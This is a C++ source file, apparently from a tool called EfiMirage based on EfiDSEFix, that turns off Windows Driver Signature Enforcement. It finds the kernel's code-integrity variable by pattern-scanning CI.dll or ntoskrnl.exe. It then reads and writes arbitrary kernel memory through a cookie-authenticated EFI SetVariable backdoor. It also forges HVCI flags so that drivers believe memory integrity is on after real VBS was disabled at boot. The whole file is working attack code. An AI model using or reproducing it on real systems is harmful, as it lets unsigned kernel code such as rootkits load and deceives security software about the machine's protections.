#include "EfiDSEFix.h"
#include "EfiCompat.h"
#include "hde/hde64.h"
#include <ntstatus.h>

#include <Protocol/EfiMirage.h>

EFI_GUID gEfiGlobalVariableGuid = EFI_GLOBAL_VARIABLE;
EFI_GUID gEfiMirageStateVariableGuid = EFIMIRAGE_STATE_VARIABLE_GUID;
EFI_GUID gMicrosoftVendorGuid = { 0x77fa9abd, 0x0359, 0x4d32, { 0xbd, 0x60, 0x28, 0xf4, 0xe7, 0x8f, 0x78, 0x4b } };

static
NTSTATUS
FindKernelModule(
	_In_ PCCH ModuleName,
	_Out_ PULONG_PTR ModuleBase
	)
{
	*ModuleBase = 0;

	ULONG Size = 0;
	NTSTATUS Status;
	if ((Status = NtQuerySystemInformation(SystemModuleInformation, nullptr, 0, &Size)) != STATUS_INFO_LENGTH_MISMATCH)
		return Status;
	
	if (Size < offsetof(RTL_PROCESS_MODULES, Modules) || Size > ULONG_MAX / 2)
		return STATUS_INFO_LENGTH_MISMATCH;
	const ULONG Capacity = 2 * Size;
	const PRTL_PROCESS_MODULES Modules = static_cast<PRTL_PROCESS_MODULES>(RtlAllocateHeap(RtlProcessHeap(), HEAP_ZERO_MEMORY, Capacity));
	if (Modules == nullptr)
		return STATUS_NO_MEMORY;
	ULONG ReturnedSize = 0;
	Status = NtQuerySystemInformation(SystemModuleInformation,
										Modules,
										Capacity,
										&ReturnedSize);
	if (!NT_SUCCESS(Status))
		goto Exit;

	if (ReturnedSize < offsetof(RTL_PROCESS_MODULES, Modules) || ReturnedSize > Capacity ||
		Modules->NumberOfModules >
			(ReturnedSize - offsetof(RTL_PROCESS_MODULES, Modules)) / sizeof(Modules->Modules[0]))
	{
		Status = STATUS_INFO_LENGTH_MISMATCH;
		goto Exit;
	}
	Status = STATUS_NOT_FOUND;
	for (ULONG i = 0; i < Modules->NumberOfModules; ++i)
	{
		const PRTL_PROCESS_MODULE_INFORMATION Module = &Modules->Modules[i];
		if (Module->OffsetToFileName < sizeof(Module->FullPathName) &&
			memchr(Module->FullPathName + Module->OffsetToFileName, 0,
				sizeof(Module->FullPathName) - Module->OffsetToFileName) != nullptr &&
			_stricmp(ModuleName, reinterpret_cast<PCHAR>(Module->FullPathName) + Module->OffsetToFileName) == 0)
		{
			*ModuleBase = reinterpret_cast<ULONG_PTR>(Module->ImageBase);
			Status = Module->ImageBase == nullptr ? STATUS_NOT_FOUND : STATUS_SUCCESS;
			break;
		}
	}

Exit:
	RtlFreeHeap(RtlProcessHeap(), 0, Modules);
	return Status;
}

// For Windows Vista/7. Credits: DSEFix by hfiref0x
static
BOOLEAN
FindCiEnabled(
	_In_ PVOID MappedBase,
	_In_ SIZE_T SizeOfImage,
	_In_ ULONG_PTR KernelBase,
	_Out_ PULONG_PTR gCiEnabledAddress
	)
{
	*gCiEnabledAddress = 0;

	for (SIZE_T i = 0; SizeOfImage >= 8 && i <= SizeOfImage - 8; ++i)
	{
		if (*reinterpret_cast<PULONG>(static_cast<PUCHAR>(MappedBase) + i) == 0x1d8806eb)
		{
			LONG Relative = 0;
			RtlCopyMemory(&Relative, static_cast<PUCHAR>(MappedBase) + i + 4, sizeof(Relative));
			const LONGLONG Offset = static_cast<LONGLONG>(i) + 8 + Relative;
			if (Offset < 0 || static_cast<ULONGLONG>(Offset) >= SizeOfImage ||
				KernelBase > static_cast<ULONG_PTR>(~static_cast<ULONG_PTR>(0)) - Offset)
				return FALSE;
			*gCiEnabledAddress = KernelBase + Offset;
			return TRUE;
		}
	}
	return FALSE;
}

// For Windows 8 and newer. Credits: DSEFix by hfiref0x.
static
BOOLEAN
ResolveRelativeTarget(
    _In_ SIZE_T InstructionOffset,
    _In_ SIZE_T InstructionLength,
    _In_ LONG Displacement,
    _In_ SIZE_T ImageSize,
    _Out_ PSIZE_T TargetOffset
    )
{
    const LONGLONG Target = static_cast<LONGLONG>(InstructionOffset) +
        static_cast<LONGLONG>(InstructionLength) + Displacement;
    if (Target < 0 || static_cast<ULONGLONG>(Target) >= ImageSize)
        return FALSE;
    *TargetOffset = static_cast<SIZE_T>(Target);
    return TRUE;
}

static
BOOLEAN
FindCiOptions(
    _In_ PVOID MappedBase,
    _In_ SIZE_T ViewSize,
    _In_ ULONG_PTR CiDllBase,
    _Out_ PULONG_PTR gCiOptionsAddress
    )
{
    *gCiOptionsAddress = 0;
    const PIMAGE_NT_HEADERS NtHeaders = GetValidatedNtHeaders(MappedBase, ViewSize);
    if (NtHeaders == nullptr)
        return 0;
    const PUCHAR Base = static_cast<PUCHAR>(MappedBase);
    const SIZE_T ImageSize = NtHeaders->OptionalHeader.SizeOfImage;
    const PUCHAR CiInitialize = static_cast<PUCHAR>(GetProcedureAddress(
        reinterpret_cast<ULONG_PTR>(MappedBase), ViewSize, "CiInitialize"));
    if (CiInitialize == nullptr)
        return 0;

    const SIZE_T InitOffset = CiInitialize - Base;
    SIZE_T CipOffset = 0;
    BOOLEAN Found = FALSE;
    ULONG CallCount = 0;
    for (SIZE_T i = 0; i < 256 && i <= ImageSize - InitOffset &&
        ImageSize - InitOffset - i >= 15; )
    {
        hde64s hs = {};
        hde64_disasm(CiInitialize + i, &hs);
        if ((hs.flags & F_ERROR) != 0 || hs.len == 0 || hs.len > ImageSize - InitOffset - i)
            break;
        const BOOLEAN IsModern = NtCurrentPeb()->OSBuildNumber >= 16299;
        const BOOLEAN Candidate = hs.len == 5 && CiInitialize[i] == (IsModern ? 0xE8 : 0xE9);
        if (Candidate && (!IsModern || ++CallCount > 1))
        {
            LONG Relative = 0;
            RtlCopyMemory(&Relative, CiInitialize + i + 1, sizeof(Relative));
            SIZE_T Target = 0;
            if (ResolveRelativeTarget(InitOffset + i, hs.len, Relative, ImageSize, &Target) &&
                AddressIsInSection(Base, Base + Target, NtHeaders, "PAGE"))
            {
                CipOffset = Target;
                Found = TRUE;
                break;
            }
        }
        i += hs.len;
    }
    if (!Found)
        return 0;

    Found = FALSE;
    SIZE_T DataOffset = 0;
    for (SIZE_T i = 0; i < 256 && i <= ImageSize - CipOffset &&
        ImageSize - CipOffset - i >= 15; )
    {
        hde64s hs = {};
        hde64_disasm(Base + CipOffset + i, &hs);
        if ((hs.flags & F_ERROR) != 0 || hs.len == 0 || hs.len > ImageSize - CipOffset - i)
            break;

        // Only the unprefixed or single-REX form has the expected RIP displacement layout.
        const PUCHAR Instruction = Base + CipOffset + i;
        const SIZE_T Prefix = hs.len == 7 && (Instruction[0] & 0xF0) == 0x40 ? 1 : 0;
        if (hs.len == 6 + Prefix && (Prefix == 0 || (Instruction[0] & 0x08) == 0) &&
            Instruction[Prefix] == 0x89 &&
            (Instruction[Prefix + 1] & 0xC7) == 0x05)
        {
            LONG CandidateRelative = 0;
            RtlCopyMemory(&CandidateRelative, Instruction + Prefix + 2, sizeof(CandidateRelative));
            SIZE_T Candidate = 0;
            if (ResolveRelativeTarget(CipOffset + i, hs.len, CandidateRelative, ImageSize, &Candidate) &&
                Candidate <= ImageSize - sizeof(ULONG) &&
                (AddressIsInSection(Base, Base + Candidate, NtHeaders, ".data") ||
                 AddressIsInSection(Base, Base + Candidate, NtHeaders, "CiPolicy")))
            {
                if (Found)
                    return 0;
                Found = TRUE;
                DataOffset = Candidate;
            }
        }
        i += hs.len;
    }
    if (!Found || CiDllBase > static_cast<ULONG_PTR>(~static_cast<ULONG_PTR>(0)) - DataOffset)
        return 0;
    *gCiOptionsAddress = CiDllBase + DataOffset;
    return 1;
}

static
NTSTATUS
FindCiOptionsVariable(
	_Out_ PVOID *CiOptionsAddress
	)
{
	*CiOptionsAddress = nullptr;

	// Map file as SEC_IMAGE
	WCHAR Path[MAX_PATH];
	constexpr CHAR NtoskrnlExe[] = "ntoskrnl.exe";
	constexpr CHAR CiDll[] = "CI.dll";

	const int PathLength = _snwprintf(Path, ARRAYSIZE(Path), L"%ls\\System32\\%hs",
		SharedUserData->NtSystemRoot,
		NtCurrentPeb()->OSBuildNumber >= 9200 ? CiDll : NtoskrnlExe);

	if (PathLength < 0 || PathLength >= static_cast<int>(ARRAYSIZE(Path)))
		return STATUS_NAME_TOO_LONG;
	Path[ARRAYSIZE(Path) - 1] = L'\0';

	PVOID MappedBase;
	SIZE_T ViewSize;
	NTSTATUS Status = MapFileSectionView(Path, &MappedBase, &ViewSize);
	if (!NT_SUCCESS(Status))
	{
		Printf(L"Failed to map %ls: 0x%08lX\n", Path, Status);
		return Status;
	}

	if (NtCurrentPeb()->OSBuildNumber >= 9200)
	{
		// Find CI.dll!g_CiOptions
		ULONG_PTR CiDllBase;
		Status = FindKernelModule(CiDll, &CiDllBase);
		if (!NT_SUCCESS(Status))
			goto Exit;

		ULONG_PTR gCiOptionsAddress;
		if (FindCiOptions(MappedBase, ViewSize, CiDllBase, &gCiOptionsAddress))
		{
			*CiOptionsAddress = reinterpret_cast<PVOID>(gCiOptionsAddress);
			Status = STATUS_SUCCESS;
		}
		else
		{
			Status = STATUS_NOT_FOUND;
		}
	}
	else
	{
		// Find ntoskrnl.exe!g_CiEnabled
		ULONG_PTR KernelBase;
		Status = FindKernelModule(NtoskrnlExe, &KernelBase);
		if (!NT_SUCCESS(Status))
			goto Exit;

		ULONG_PTR gCiEnabledAddress;
		if (FindCiEnabled(MappedBase, ViewSize, KernelBase, &gCiEnabledAddress))
		{
			*CiOptionsAddress = reinterpret_cast<PVOID>(gCiEnabledAddress);
			Status = STATUS_SUCCESS;
		}
		else
		{
			Status = STATUS_NOT_FOUND;
		}
	}
	
Exit:
	NtUnmapViewOfSection(NtCurrentProcess, MappedBase);
	return Status;
}

//
// The driver publishes the fake-VBS flag only after the boot policy that keeps real VBS off
// has been written. Reported kernel state alone cannot distinguish emulation from real VBS.
//
static
BOOLEAN
IsEmulationActive(
	_In_ UINT32 Flag
	)
{
	UNICODE_STRING Name;
	RtlInitUnicodeString(&Name, EFIMIRAGE_STATE_VARIABLE_NAME);

	EFIMIRAGE_STATE_DATA State = {};
	ULONG Size = sizeof(State);
	ULONG Attributes = 0;
	CONST NTSTATUS Status = NtQuerySystemEnvironmentValueEx(&Name,
														const_cast<LPGUID>(&gEfiMirageStateVariableGuid),
														&State,
														&Size,
														&Attributes);
	if (!NT_SUCCESS(Status) || Size != sizeof(State))
		return FALSE;
	if (State.Magic != EFIMIRAGE_STATE_MAGIC || State.Version != EFIMIRAGE_STATE_VERSION)
		return FALSE;

	return (State.Flags & Flag) != 0;
}

#define EFIMIRAGE_VBS_CI_REPORTED 0x1
#define EFIMIRAGE_VBS_IUM_REPORTED 0x2

static
UINT8
GetVbsReportFlags(
	)
{
	UINT8 Flags = 0;
	SYSTEM_CODEINTEGRITY_INFORMATION CodeIntegrityInfo = {};
	CodeIntegrityInfo.Length = sizeof(CodeIntegrityInfo);
	NTSTATUS Status = NtQuerySystemInformation(SystemCodeIntegrityInformation,
											&CodeIntegrityInfo,
											sizeof(CodeIntegrityInfo),
											nullptr);
	if (NT_SUCCESS(Status) &&
		(CodeIntegrityInfo.CodeIntegrityOptions &
			(CODEINTEGRITY_OPTION_HVCI_KMCI_ENABLED | CODEINTEGRITY_OPTION_HVCI_IUM_ENABLED)) != 0)
		Flags |= EFIMIRAGE_VBS_CI_REPORTED;

	SYSTEM_ISOLATED_USER_MODE_INFORMATION IumInfo = {};
	Status = NtQuerySystemInformation(SystemIsolatedUserModeInformation,
									&IumInfo,
									sizeof(IumInfo),
									nullptr);
	if (NT_SUCCESS(Status) && (IumInfo.SecureKernelRunning || IumInfo.HvciEnabled))
		Flags |= EFIMIRAGE_VBS_IUM_REPORTED;

	return Flags;
}

BOOLEAN
IsVbsEmulationActive(
	)
{
	return IsEmulationActive(EFIMIRAGE_STATE_FLAG_FAKE_VBS) &&
		GetVbsReportFlags() == (EFIMIRAGE_VBS_CI_REPORTED | EFIMIRAGE_VBS_IUM_REPORTED);
}

static
BOOLEAN
IsVbsEnabled(
	)
{
	// A VBS state that this boot is only emulating does not block kernel memory writes.
	if (IsEmulationActive(EFIMIRAGE_STATE_FLAG_FAKE_VBS))
		return FALSE;
	return GetVbsReportFlags() != 0;
}

static
NTSTATUS
WriteToCiOptions(
	_In_ PVOID CiVariableAddress,
	_In_ ULONG CiOptionsValue,
	_Out_opt_ PULONG OldCiOptionsValue,
	_In_ BOOLEAN ReadOnly
	);

//
// Adds the HVCI bits a real memory-integrity machine carries in g_CiOptions, leaving the low
// enforcement bits alone. Used by -a so kernel drivers that read the variable directly see the
// same value they would on a VBS machine.
//
NTSTATUS
SetCiOptionsHvciBits(
	)
{
	PVOID CiOptionsAddress;
	NTSTATUS Status = FindCiOptionsVariable(&CiOptionsAddress);
	if (!NT_SUCCESS(Status))
		return Status;

	Status = TestSetVariableHook();
	if (!NT_SUCCESS(Status))
		return Status;

	ULONG Current = 0;
	Status = WriteToCiOptions(CiOptionsAddress, 0, &Current, TRUE);
	if (!NT_SUCCESS(Status))
		return Status;

	CONST ULONG Wanted = Current | EFIMIRAGE_HVCI_OPTIONS_MASK;
	if (Wanted == Current)
		return STATUS_SUCCESS;

	return WriteToCiOptions(CiOptionsAddress, Wanted, nullptr, FALSE);
}

NTSTATUS
TestSetVariableHook(
	)
{
	UINT16 Mz;

	if (IsVbsEnabled())
	{
		Printf(L"Error: VBS (Virtualization Based Security) is enabled and running on this system.\n"
			"Attempting to read or write to or from kernel space using EFI runtime services will result in a bugcheck.\n"
			"Either the EfiMirage DXE driver is not loaded, or it failed to disable VBS during boot.\n"
			"Not continuing.\n");
		return STATUS_NOT_SUPPORTED;
	}

	// Find some kernel address to read
	ULONG_PTR HalBase;
	NTSTATUS Status = FindKernelModule("hal.dll", &HalBase);
	if (!NT_SUCCESS(Status))
		return Status;

	// Set up the struct for a backdoor kernel mode read. See WriteToCiOptions for explanations
	EFIMIRAGE_BACKDOOR_DATA BackdoorData;
	RtlZeroMemory(&BackdoorData, sizeof(BackdoorData));
	BackdoorData.CookieValue = EFIMIRAGE_BACKDOOR_COOKIE_VALUE;
	BackdoorData.KernelAddress = reinterpret_cast<PVOID>(HalBase);
	BackdoorData.u.Qword = UINT64_MAX; // Bogus value to verify write-back after the read operation
	BackdoorData.Size = sizeof(UINT16);
	BackdoorData.ReadOnly = TRUE;

	// Call SetVariable()
	UNICODE_STRING VariableName = RTL_CONSTANT_STRING(EFIMIRAGE_BACKDOOR_VARIABLE_NAME);
	Status = NtSetSystemEnvironmentValueEx(&VariableName,
											EFIMIRAGE_BACKDOOR_VARIABLE_GUID,
											&BackdoorData,
											EFIMIRAGE_BACKDOOR_VARIABLE_DATASIZE,
											EFIMIRAGE_BACKDOOR_VARIABLE_ATTRIBUTES);
	if (!NT_SUCCESS(Status))
	{
		Printf(L"Failure: NtSetSystemEnvironmentValueEx error 0x%08lX\n", Status);
	}
	else if (BackdoorData.u.Qword == UINT64_MAX)
	{
		Printf(L"Failure: EFI SetVariable() did not return any data.\n");

		// Clean up, since we actually wrote a variable to NVRAM here...
		NtSetSystemEnvironmentValueEx(&VariableName,
									EFIMIRAGE_BACKDOOR_VARIABLE_GUID,
									nullptr,
									0,
									EFIMIRAGE_BACKDOOR_VARIABLE_ATTRIBUTES);
		Status = STATUS_NO_SUCH_DEVICE;
	}

	if (!NT_SUCCESS(Status))
	{
		Printf(L"The EfiMirage DXE driver is either not loaded in SETVARIABLE_HOOK mode, or it is malfunctioning.\n");
		return Status;
	}

	// Check if hal.dll still starts with "MZ"
	Mz = static_cast<UINT16>(BackdoorData.u.s.Word);
	if (Mz != 0x5A4D)
	{
		Printf(L"Failure: received unexpected data from test read of 0x%p. Expected: 4D 5A, received: %02X %02X.\n",
			reinterpret_cast<PVOID>(HalBase), reinterpret_cast<PUCHAR>(&Mz)[0], reinterpret_cast<PUCHAR>(&Mz)[1]);
		Status = STATUS_INVALID_IMAGE_NOT_MZ; // Literally
	}

	return Status;
}

static
NTSTATUS
WriteToCiOptions(
	_In_ PVOID CiVariableAddress,
	_In_ ULONG CiOptionsValue,
	_Out_opt_ PULONG OldCiOptionsValue,
	_In_ BOOLEAN ReadOnly
	)
{
	if (OldCiOptionsValue != nullptr)
		*OldCiOptionsValue = CODEINTEGRITY_OPTION_ENABLED;

	// Number of bytes to write: 1 on Windows 7, 4 on lesser OSes
	const UINT32 CiPatchSize = NtCurrentPeb()->OSBuildNumber >= 9200
		? sizeof(UINT32)
		: sizeof(UINT8);

	// Set up the struct for a backdoor kernel mode R/W
	EFIMIRAGE_BACKDOOR_DATA BackdoorData;
	RtlZeroMemory(&BackdoorData, sizeof(BackdoorData));
	BackdoorData.CookieValue = EFIMIRAGE_BACKDOOR_COOKIE_VALUE;	// Authentication cookie
	BackdoorData.KernelAddress = CiVariableAddress;				// Address to write to
	if (CiPatchSize == sizeof(UINT32))							// Set the appropriate field to our desired value (e.g. 0 to disable DSE)
		BackdoorData.u.s.Dword = static_cast<UINT32>(CiOptionsValue);
	else if (CiPatchSize == sizeof(UINT8))
		BackdoorData.u.s.Byte = static_cast<UINT8>(CiOptionsValue);
	BackdoorData.Size = CiPatchSize;							// Determines which field the value will be read/written from/to
	BackdoorData.ReadOnly = ReadOnly;							// Whether this is a read or read + write

	// Call NtSetSystemEnvironmentValueEx -> [...] -> hal!HalSetEnvironmentVariableEx -> hal!HalEfiSetEnvironmentVariable -> EfiRT->SetVariable.
	// On Windows >= 8 it is possible to use SetFirmwareEnvironmentVariableExW. We use the syscall directly because it exists on Windows 7 and Vista.
	UNICODE_STRING VariableName = RTL_CONSTANT_STRING(EFIMIRAGE_BACKDOOR_VARIABLE_NAME);
	NTSTATUS Status = NtSetSystemEnvironmentValueEx(&VariableName,
											EFIMIRAGE_BACKDOOR_VARIABLE_GUID,
											&BackdoorData,
											EFIMIRAGE_BACKDOOR_VARIABLE_DATASIZE,
											EFIMIRAGE_BACKDOOR_VARIABLE_ATTRIBUTES);
	if (!NT_SUCCESS(Status))
	{
		Printf(L"NtSetSystemEnvironmentValueEx: error 0x%08lX\n", Status);
		return Status;
	}

	const ULONG OldCiOptions = CiPatchSize == sizeof(UINT32)
		? static_cast<ULONG>(BackdoorData.u.s.Dword)
		: static_cast<ULONG>(BackdoorData.u.s.Byte);

	if (OldCiOptionsValue != nullptr)
	{
		// Return the previous value of g_CiOptions/g_CiEnabled
		*OldCiOptionsValue = OldCiOptions;
	}

	return STATUS_SUCCESS;
}

NTSTATUS
AdjustCiOptions(
	_In_ ULONG CiOptionsValue,
	_Out_opt_ PULONG OldCiOptionsValue,
	_In_ BOOLEAN ReadOnly,
	_In_ BOOLEAN PreserveHvciBits
	)
{
	if (OldCiOptionsValue != nullptr)
		*OldCiOptionsValue = CODEINTEGRITY_OPTION_ENABLED;

	// Find CI!g_CiOptions/nt!g_CiEnabled
	PVOID CiOptionsAddress;
	NTSTATUS Status = FindCiOptionsVariable(&CiOptionsAddress);
	if (!NT_SUCCESS(Status))
	{
		Printf(L"Failed to find %ls address: error 0x%08lX.\n", (NtCurrentPeb()->OSBuildNumber >= 9200 ? L"CI!g_CiOptions" : L"nt!g_CiEnabled"), Status);
		return Status;
	}

	Printf(L"%ls at 0x%p.\n", (NtCurrentPeb()->OSBuildNumber >= 9200 ? L"CI!g_CiOptions" : L"nt!g_CiEnabled"), CiOptionsAddress);

	// Preserve real HVCI bits for ordinary toggles, but honor every bit of an explicit -e value.
	ULONG Current = 0;
	Status = TestSetVariableHook();
	if (!NT_SUCCESS(Status))
		return Status;

	if (!ReadOnly && PreserveHvciBits)
	{
		CONST NTSTATUS ReadStatus = WriteToCiOptions(CiOptionsAddress, 0, &Current, TRUE);
		if (!NT_SUCCESS(ReadStatus))
		{
			Printf(L"Failed to read the current value: 0x%08lX.\n", ReadStatus);
			return ReadStatus;
		}
		Current &= EFIMIRAGE_HVCI_OPTIONS_MASK;
	}

	// Enable/disable CI
	Status = WriteToCiOptions(CiOptionsAddress,
							CiOptionsValue | Current,
							OldCiOptionsValue,
							ReadOnly);
	return Status;
}
